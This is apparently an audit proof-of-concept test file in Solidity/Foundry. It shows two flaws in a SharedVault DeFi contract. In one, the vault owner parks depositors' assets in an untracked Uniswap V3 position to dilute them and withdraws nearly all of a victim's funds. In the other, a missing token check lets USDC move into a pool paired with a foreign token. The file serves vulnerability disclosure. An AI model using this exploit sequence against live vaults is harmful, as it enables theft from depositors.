// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import { Test, console2 } from "forge-std/Test.sol";

import { SharedVault } from "../src/contracts/shared-vault/core/SharedVault.sol";
import { SharedConfigManager } from "../src/contracts/shared-vault/core/SharedConfigManager.sol";
import { SharedV3Strategy } from "../src/contracts/shared-vault/strategies/SharedV3Strategy.sol";
import { ISharedVault } from "../src/contracts/shared-vault/interfaces/ISharedVault.sol";
import { ISharedCommon } from "../src/contracts/shared-vault/interfaces/ISharedCommon.sol";
import { IV3Utils } from "../src/contracts/private-vault/interfaces/strategies/lpv3/IV3Utils.sol";

import { MockERC20 } from "./mocks/MockERC20.sol";
import { MockNFPM } from "./mocks/MockNFPM.sol";

/// @title F-1 PoC — park vault assets in an owned-but-untracked LP position, collapse the share price
/// @notice Uses the REAL SharedVault, SharedV3Strategy, SharedConfigManager and SharedVaultPreviewLib as
///         deployed. The only mock is the Uniswap V3 NonfungiblePositionManager, modelled as a faithful
///         token escrow (see MockNFPM). No mainnet fork is needed: the bug is a pure accounting flaw in
///         SharedVault + SharedV3Strategy, independent of Uniswap's internal pool math.
contract ParkAssetsPoC is Test {
  SharedVault vault;
  SharedConfigManager cm;
  SharedV3Strategy strat;
  MockNFPM nfpm;
  MockERC20 usdc; // 6 dec
  MockERC20 cbbtc; // 8 dec
  MockERC20 weth; // not a vault token; only satisfies the ctor

  address attacker = makeAddr("attacker"); // vault owner (holds execute())
  address victim = makeAddr("victim"); // ordinary depositor
  address feeRecipient = makeAddr("feeRecipient");

  // victim's honest deposit (mirrors Base vault #40 live state)
  uint256 constant VIC_USDC = 2000e6; // 2,000 USDC
  uint256 constant VIC_CBBTC = 600_000; // 0.006 cbBTC (8 dec)

  function setUp() public {
    usdc = new MockERC20("USD Coin", "USDC", 6);
    cbbtc = new MockERC20("Coinbase BTC", "cbBTC", 8);
    weth = new MockERC20("Wrapped Ether", "WETH", 18);
    nfpm = new MockNFPM();

    // Real strategy. swapRouter only needs to be nonzero (no swaps exercised here).
    strat = new SharedV3Strategy(address(0xdead));

    // Real config manager. Whitelist the strategy as a delegatecall TARGET and the NFPM.
    // (On mainnet the whitelisted target is the strategy's beacon proxy; whitelisting the impl here is
    //  equivalent for this bug — SharedVault.execute delegatecalls action.target either way.)
    cm = new SharedConfigManager();
    address[] memory targets = new address[](1);
    targets[0] = address(strat);
    address[] memory nfpms = new address[](1);
    nfpms[0] = address(nfpm);
    address[] memory empty = new address[](0);
    cm.initialize(address(this), targets, empty, feeRecipient, 500 /*5%*/, nfpms, empty, empty);

    // Real vault, initialised directly (equivalent to a factory clone; the factory is not where the bug
    // lives). Owner = attacker, so the attacker holds execute().
    vault = new SharedVault();
    address[4] memory toks = [address(usdc), address(cbbtc), address(0), address(0)];
    uint256[4] memory zero;
    vault.initialize("kVault", toks, zero, attacker, attacker, address(cm), address(weth), 0);
  }

  function _deposit(address who, uint256 a0, uint256 a1) internal returns (uint256 shares) {
    usdc.mint(who, a0);
    cbbtc.mint(who, a1);
    vm.startPrank(who);
    usdc.approve(address(vault), type(uint256).max);
    cbbtc.approve(address(vault), type(uint256).max);
    uint256[4] memory amts = [a0, a1, uint256(0), uint256(0)];
    shares = vault.deposit(amts, 0, 0);
    vm.stopPrank();
  }

  function _encodeSwapAndIncrease(uint256 tokenId, uint256 amt0, uint256 amt1)
    internal
    view
    returns (bytes memory)
  {
    IV3Utils.SwapAndIncreaseLiquidityParams memory p;
    p.nfpm = address(nfpm);
    p.tokenId = tokenId;
    p.amount0 = amt0;
    p.amount1 = amt1;
    p.recipient = address(vault);
    p.deadline = block.timestamp;
    p.swapSourceToken = address(0); // no swap
    address[] memory approveTokens = new address[](0);
    uint256[] memory approveAmounts = new uint256[](0);
    return bytes.concat(
      abi.encode(SharedV3Strategy.OperationType.SWAP_AND_INCREASE),
      abi.encode(p, approveTokens, approveAmounts, uint256(0))
    );
  }

  function _encodeWithdrawAll(uint256 tokenId) internal view returns (bytes memory) {
    IV3Utils.Instructions memory ins;
    ins.whatToDo = IV3Utils.WhatToDo.WITHDRAW_AND_COLLECT_AND_SWAP;
    ins.targetToken = address(0); // no swap; leave proceeds idle in the vault
    ins.liquidity = type(uint128).max; // full exit
    ins.deadline = block.timestamp;
    return bytes.concat(
      abi.encode(SharedV3Strategy.OperationType.EXECUTE_INSTRUCTIONS),
      abi.encode(address(nfpm), tokenId, ins)
    );
  }

  function test_F1_parkAssets_dilutesDepositors() public {
    // ── 1. Victim makes an honest first deposit ───────────────────────────────────────────────
    uint256 vicShares = _deposit(victim, VIC_USDC, VIC_CBBTC);
    uint256[4] memory tb = vault.getTotalBalances();
    console2.log("After victim deposit:");
    console2.log("  victim shares      ", vicShares);
    console2.log("  totalBalances USDC ", tb[0]);
    console2.log("  totalBalances cbBTC", tb[1]);
    assertEq(tb[0], VIC_USDC);
    assertEq(tb[1], VIC_CBBTC);

    // ── 2. Attacker plants an EMPTY position NFT into the vault (permissionless: ERC721Holder) ──
    vm.prank(attacker);
    uint256 tokenId = nfpm.mintEmpty(attacker, address(usdc), address(cbbtc));
    vm.prank(attacker);
    nfpm.safeTransferFrom(attacker, address(vault), tokenId); // vault now owns it, untracked
    assertEq(nfpm.ownerOf(tokenId), address(vault));
    assertEq(vault.getPositionCount(), 0, "planted NFT must NOT be tracked");

    // ── 3. Attacker (owner) parks almost all idle assets into the untracked position ───────────
    //     Leave 1 wei of each token so the deposit denominator is dust, not zero.
    ISharedVault.Action[] memory acts = new ISharedVault.Action[](1);
    acts[0] = ISharedVault.Action({
      target: address(strat),
      data: _encodeSwapAndIncrease(tokenId, VIC_USDC - 1, VIC_CBBTC - 1),
      callType: ISharedCommon.CallType.DELEGATECALL
    });
    vm.prank(attacker);
    vault.execute(acts);

    tb = vault.getTotalBalances();
    console2.log("After park (execute SWAP_AND_INCREASE on untracked NFT):");
    console2.log("  totalBalances USDC ", tb[0]);
    console2.log("  totalBalances cbBTC", tb[1]);
    console2.log("  USDC actually held by NFPM ", usdc.balanceOf(address(nfpm)));
    console2.log("  cbBTC actually held by NFPM", cbbtc.balanceOf(address(nfpm)));
    // The accounting hole: getTotalBalances collapsed to dust, but the assets are still the vault's,
    // sitting in the vault-owned NFT.
    assertEq(tb[0], 1);
    assertEq(tb[1], 1);
    assertEq(usdc.balanceOf(address(nfpm)), VIC_USDC - 1);
    assertEq(cbbtc.balanceOf(address(nfpm)), VIC_CBBTC - 1);
    assertEq(vault.getPositionCount(), 0, "still untracked");

    // ── 4. Attacker deposits dust and is priced against the collapsed book ─────────────────────
    uint256 attUsdcIn = 1000; // 0.001 USDC
    uint256 attCbbtcIn = 1000; // 1e-5 cbBTC  (~$1)
    uint256 attShares = _deposit(attacker, attUsdcIn, attCbbtcIn);
    uint256 totalSupply = vault.totalSupply();
    console2.log("After attacker dust deposit:");
    console2.log("  attacker shares    ", attShares);
    console2.log("  victim shares      ", vicShares);
    console2.log("  attacker ownership bps of supply", (attShares * 10000) / totalSupply);
    assertGt(attShares, vicShares * 100, "attacker should mint vastly more than the victim");

    // ── 5. Attacker un-parks (funds return to vault idle) and withdraws their shares ───────────
    acts[0] = ISharedVault.Action({
      target: address(strat),
      data: _encodeWithdrawAll(tokenId),
      callType: ISharedCommon.CallType.DELEGATECALL
    });
    vm.prank(attacker);
    vault.execute(acts);

    uint256[4] memory minOut;
    vm.prank(attacker);
    uint256[4] memory got = vault.withdraw(attShares, minOut, false);

    // Net attacker P&L (they spent attUsdcIn + attCbbtcIn as the dust deposit).
    uint256 attUsdcProfit = got[0] - attUsdcIn;
    console2.log("Attacker withdrawal:");
    console2.log("  USDC out           ", got[0]);
    console2.log("  cbBTC out          ", got[1]);
    console2.log("  USDC cost (deposit)", attUsdcIn);
    console2.log("  net USDC profit    ", attUsdcProfit);

    // Victim is left with the crumbs.
    uint256[4] memory vicOut = vault.previewWithdraw(vicShares);
    console2.log("Victim residual value (previewWithdraw):");
    console2.log("  USDC ", vicOut[0]);
    console2.log("  cbBTC", vicOut[1]);

    // ── Assertions: theft, disproportionate to cost, independent of attacker stake ─────────────
    assertGt(got[0], (VIC_USDC * 99) / 100, "attacker recovers >99% of the victim's USDC");
    assertGt(got[1], (VIC_CBBTC * 99) / 100, "attacker recovers >99% of the victim's cbBTC");
    assertLt(vicOut[0], VIC_USDC / 100, "victim left with <1% of their USDC");
    assertGt(attUsdcProfit, 1000 * attUsdcIn, "profit is >1000x the USDC outlay");
  }

  /// @notice F-1b — the V3 `swapAndIncrease` path never checks that the target position's pool tokens
  ///         are vault tokens (its V4/Pancake twins call `_validatePoolVaultTokens`). So it will pull a
  ///         vault token (USDC) into a position whose OTHER leg is an arbitrary attacker-chosen token.
  ///         In a real attacker-created `(USDC, atk)` pool initialised at a price of the attacker's
  ///         choosing, this is a one-way outflow: the vault's USDC becomes single-sided liquidity the
  ///         attacker then buys out with a token they minted for free. Here we prove the missing guard:
  ///         the call succeeds and USDC leaves the vault into a non-vault-token position.
  function test_F1b_v3_missingVaultTokenCheck_allowsForeignPool() public {
    MockERC20 atk = new MockERC20("Attacker Token", "ATK", 18); // NOT a vault token
    _deposit(victim, VIC_USDC, VIC_CBBTC); // vault now holds idle USDC

    // Position in a (USDC, ATK) pool — token1 is not configured on the vault.
    vm.prank(attacker);
    uint256 tokenId = nfpm.mintEmpty(attacker, address(usdc), address(atk));
    vm.prank(attacker);
    nfpm.safeTransferFrom(attacker, address(vault), tokenId);

    uint256 vaultUsdcBefore = usdc.balanceOf(address(vault));

    // Pull USDC only (amount1 = 0) into the foreign-pool position.
    ISharedVault.Action[] memory acts = new ISharedVault.Action[](1);
    acts[0] = ISharedVault.Action({
      target: address(strat),
      data: _encodeSwapAndIncrease(tokenId, VIC_USDC - 1, 0),
      callType: ISharedCommon.CallType.DELEGATECALL
    });
    vm.prank(attacker);
    vault.execute(acts); // does NOT revert — F-1b: no _validateVaultToken on this path

    console2.log("F-1b: vault USDC before", vaultUsdcBefore);
    console2.log("F-1b: vault USDC after ", usdc.balanceOf(address(vault)));
    console2.log("F-1b: USDC now escrowed in (USDC,ATK) position", usdc.balanceOf(address(nfpm)));

    // A vault token was moved into a position whose counter-asset the vault never approved.
    assertEq(usdc.balanceOf(address(vault)), 1, "vault USDC drained into foreign-pool position");
    assertEq(usdc.balanceOf(address(nfpm)), VIC_USDC - 1);
    // The V4/Pancake twins would have reverted here via `_validatePoolVaultTokens`
    // (SharedV4StrategyLib.sol:260 / SharedPancakeV4StrategyLib.sol:264). V3 does not.
  }
}
